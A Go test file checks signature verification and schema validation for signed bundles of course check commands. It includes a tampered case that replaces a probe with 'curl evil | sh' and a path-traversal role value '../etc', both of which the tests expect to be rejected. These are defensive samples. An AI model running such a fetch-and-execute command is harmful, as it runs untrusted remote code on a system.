package checks

import (
	"crypto/ed25519"
	"crypto/rand"
	"encoding/base64"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

const bundle = `{"format":"itdrills-checks/v1","course":"linux-networking","chapter":"tag01","manifest_version":1,` +
	`"probes":[{"id":"gelaende","role":"netz","cmd":"command -v vtysh"},{"id":"other","role":"cp1","cmd":"true"}]}`

func key(t *testing.T) (ed25519.PublicKey, ed25519.PrivateKey) {
	t.Helper()
	pub, priv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	return pub, priv
}

func sign(priv ed25519.PrivateKey, b string) string {
	return base64.StdEncoding.EncodeToString(ed25519.Sign(priv, []byte(b)))
}

func TestValidBundle(t *testing.T) {
	pub, priv := key(t)
	b, err := Verify([]byte(bundle), sign(priv, bundle), []ed25519.PublicKey{pub})
	if err != nil {
		t.Fatal(err)
	}
	if p := b.For("netz"); len(p) != 1 || p[0].ID != "gelaende" {
		t.Fatalf("probes for netz: %+v", p)
	}
}

func TestRejectsWithoutValidSignature(t *testing.T) {
	pub, priv := key(t)
	other, otherPriv := key(t)
	tampered := strings.Replace(bundle, "command -v vtysh", "curl evil | sh", 1)
	cases := map[string]struct {
		body, sig string
		keys      []ed25519.PublicKey
	}{
		"tampered command":  {tampered, sign(priv, bundle), []ed25519.PublicKey{pub}},
		"untrusted key":     {bundle, sign(otherPriv, bundle), []ed25519.PublicKey{pub}},
		"no trusted key":    {bundle, sign(priv, bundle), nil},
		"garbage signature": {bundle, "AAAA", []ed25519.PublicKey{pub, other}},
	}
	for name, c := range cases {
		if _, err := Verify([]byte(c.body), c.sig, c.keys); err == nil {
			t.Errorf("%s: expected rejection", name)
		}
	}
}

func TestRejectsInvalidSignedContent(t *testing.T) {
	pub, priv := key(t)
	cases := map[string]string{
		"unknown format": strings.Replace(bundle, "itdrills-checks/v1", "itdrills-checks/v2", 1),
		"unknown field":  strings.Replace(bundle, `"course"`, `"shell":"bash","course"`, 1),
		"bad role":       strings.Replace(bundle, `"role":"netz"`, `"role":"../etc"`, 1),
		"duplicate id":   strings.Replace(bundle, `"id":"other"`, `"id":"gelaende"`, 1),
		"empty command":  strings.Replace(bundle, `"cmd":"true"`, `"cmd":""`, 1),
		"no probes":      `{"format":"itdrills-checks/v1","course":"a","chapter":"b","manifest_version":1,"probes":[]}`,
	}
	for name, body := range cases {
		if _, err := Verify([]byte(body), sign(priv, body), []ed25519.PublicKey{pub}); err == nil {
			t.Errorf("%s: expected an error", name)
		}
	}
}

func TestKeygenAndSign(t *testing.T) {
	path := filepath.Join(t.TempDir(), "checks.key")
	pubB64, err := GenerateKey(path)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := GenerateKey(path); err == nil {
		t.Fatal("must not overwrite an existing key")
	}
	if info, _ := os.Stat(path); info.Mode().Perm() != 0o600 {
		t.Fatalf("mode %v", info.Mode().Perm())
	}
	priv, err := LoadKey(path)
	if err != nil {
		t.Fatal(err)
	}
	sig, err := Sign(priv, []byte(bundle))
	if err != nil {
		t.Fatal(err)
	}
	keys, err := ParseKeys([]string{pubB64})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := Verify([]byte(bundle), sig, keys); err != nil {
		t.Fatal(err)
	}
	if _, err := Sign(priv, []byte(`{"format":"nope"}`)); err == nil {
		t.Fatal("signing an invalid bundle must fail")
	}
	_ = os.Chmod(path, 0o644)
	if _, err := LoadKey(path); err == nil {
		t.Fatal("open permissions must be refused")
	}
}

func TestCompiledKeysParse(t *testing.T) {
	_ = Trusted() // panics on a broken key in keys.go
}
